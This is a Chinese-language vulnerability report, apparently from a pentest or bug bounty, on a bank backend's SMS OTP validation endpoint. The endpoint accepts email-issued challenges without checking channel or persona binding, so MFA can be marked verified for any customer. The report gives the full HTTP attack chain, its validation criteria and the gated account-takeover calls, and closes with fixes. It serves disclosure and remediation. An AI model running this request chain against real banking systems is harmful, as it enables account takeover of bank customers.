# OBI BFF 跨通道 OTP 验证态共享（邮箱挑战 → 短信验证接口）

## 一句话

`/obi/usuarios/api/claves/sms/validacion` 只按 `identificador + 6 位码` 核销共享挑战存储，
**不校验挑战来源通道、不校验挑战绑定的 `id_persona`**。因此可以用 static 站匿名签发的
「邮箱 OTP」让它把任意 persona 置为「短信 MFA 已验证」。

## 攻击链（4 步）

```
[attacker]
   │ 1. POST https://static.<bank>/api/otp/new   {"email": <自控邮箱>, "id_persona": 99999999}
   │    ← 202 {"identificador": "<uuid>", "estado":"PENDIENTE_ENVIO"}
   │ 2. 读自控邮箱：no-reply 发来「Tu código de validación」= 6 位码
   │ 3. POST https://personas.<bank>/obi/usuarios/api/claves/sms/validacion
   │      {"id_persona": 99999999, "identificador": "<uuid>", "clave_sms": "<邮箱码>"}
   │    ← 202 {}            ← 服务端认为「SMS 已验证」成立
   ▼ 4. 带已验证态去打注册/改密（受 CCDH/REGDH 全局开关约束）
```

## 请求细节

### 步骤 1：匿名签发邮箱 OTP

```http
POST /api/otp/new HTTP/1.1
Host: static.<bank>
Content-Type: application/json

{"email":"<attacker-mailbox>","id_persona":"99999999"}
```

```http
HTTP/1.1 202 Accepted
{"id_notificacion":575164947,"id_persona":99999999,
 "identificador":"3adde98e-7409-43fb-8652-bad4f824bf32","estado":"PENDIENTE_ENVIO"}
```

要点：`id_persona` 完全由客户端指定，且**不做存在性校验**；
`email` 是投递目标，因此码必然落在攻击者手里。

### 步骤 2：读信

邮件主题 `Tu código de validación`，发件人 `no-reply@<bank>`，正文 6 位数字。
（用 api.mail.tm 之类临时邮箱 API 轮询 `/messages` 即可自动化。）

### 步骤 3：打短信验证接口（核心越权点）

```http
POST /obi/usuarios/api/claves/sms/validacion HTTP/1.1
Host: personas.<bank>
Content-Type: application/json
X-Canal: obi
X-Usuario: fe-usuarios
X-Aplicacion: fe-usuarios

{"id_persona":"99999999","identificador":"3adde98e-7409-43fb-8652-bad4f824bf32","clave_sms":"100581"}
```

```http
HTTP/1.1 202 Accepted
Content-Length: 2

{}
```

语义问题有两层：
1. **通道未绑定**：挑战由「邮箱 OTP」服务签发，却能被「SMS 验证」换掉；
2. **归属未校验**：`id_persona` 与挑战记录无一致性检查，不存在的号也通过。

## 判据（必须四条都成立，否则是假阳性）

| 用例 | 期望 | 说明 |
|---|---|---|
| 正确 identificador + 正确码 | `202 {}` (2B) | 真实状态变更 |
| 同 body 重放 | `409 {"codigo":409,"origen":"ClaveController"}` | 一次性消费，排除「任何请求都 202」 |
| 随机 UUID + 随机码 | `500 {"origen":"ClaveController"}` | 按 identificador 查表，查不到抛异常 |
| 缺 `identificador` | `400`，错误体含 `ClaveController.ValidacionClaveSms` | 确认命中该控制器 |
| `id_persona=99999999`（不存在） | `202 {}` | 证明不校验归属 |

每组新挑战都要重新走一遍步骤 1，不能复用 `identificador`。

## 消费面（现状：被业务开关拦住）

```http
POST /obi/usuarios/api/usuarios/credenciales/resetear-usuario-contrasena/
{"data":{"id_persona":99999999,"nueva_clave":"…","tipo_mfa":"ClaveCanales",
         "clave_canales":"…","identificador":"<已验证>","token":"<邮箱码>"}}
→ 403 {"codigo":403,"errores":[{"codigo":"CCDH","origen":"UsuarioController",
       "detalle":"Por tu seguridad, el cambio de clave no está disponible en este momento"}]}

POST /obi/usuarios/api/usuarios/credenciales/nuevo-modelo/
{"data":{"nuevo_usuario":"…","clave":"…","clave_canales":"…","id_persona":99999999,
         "identificador":"<已验证>","token":"<邮箱码>","email":"<attacker>","sms_validado":true}}
→ 403 {"codigo":403,"errores":[{"codigo":"REGDH","origen":"UsuarioController",
       "detalle":"La registración no está disponible en este momento"}]}
```

排查结论（实测）：
- `CCDH`/`REGDH` 在参数校验与 MFA 校验**之前**拦截，属服务端全局业务开关；
- 加 trailing slash、换 8 种 `X-Canal`（obi/mobile/app/android/ios/web/homebanking/empresa）结果逐字节一致 → 不按请求头分流；
- `GET .../configuraciones/api/DigitalCredentials/EnableRegistracion` = `{"value":false}`，`.../configuraciones/autogestion` = `cambio_clave_habilitado=false`；
- `.../usuarios/autenticacion`、`.../softToken/validacion` 在该部署 404（未挂载）；
- `.../usuarios/migracion` 前置有服务端按 persona 查表的 token 门（401 无关联 token），不可注入。

→ **本漏洞当前是「高危前置原语」**：拿到的是 MFA 状态位，不是会话。
一旦注册/改密开关翻转，这条链无需真实客户手机即可完成注册或改密（ATO）。

## 修复建议

1. 邮箱 OTP 与短信 OTP 使用**独立挑战命名空间/类型字段**，验证接口强制校验 `channel` 匹配；
2. 挑战记录必须绑定 `id_persona`（或会话身份），验证时做归属比对；
3. `sms/validacion` 成功后返回一次性票据（绑定 persona+用途+短 TTL），业务侧校验票据而非仅凭 `identificador`；
4. 注册/改密的 MFA 判定不能只信客户端传的 `sms_validado` 字段，需服务端回查流程状态。

## 与已有条目的关系

- `express-api-otp-new-unauth-email-otp-issue`：只覆盖步骤 1（匿名签发）。
- `obi-personas-claves-sms-unauth-otp-send`：只覆盖短信发码侧（`POST .../claves/sms`）。
- 本条是两者之间缺的**桥**：异通道挑战被短信验证接口受理 + 不校验 persona 归属 → 验证态共享。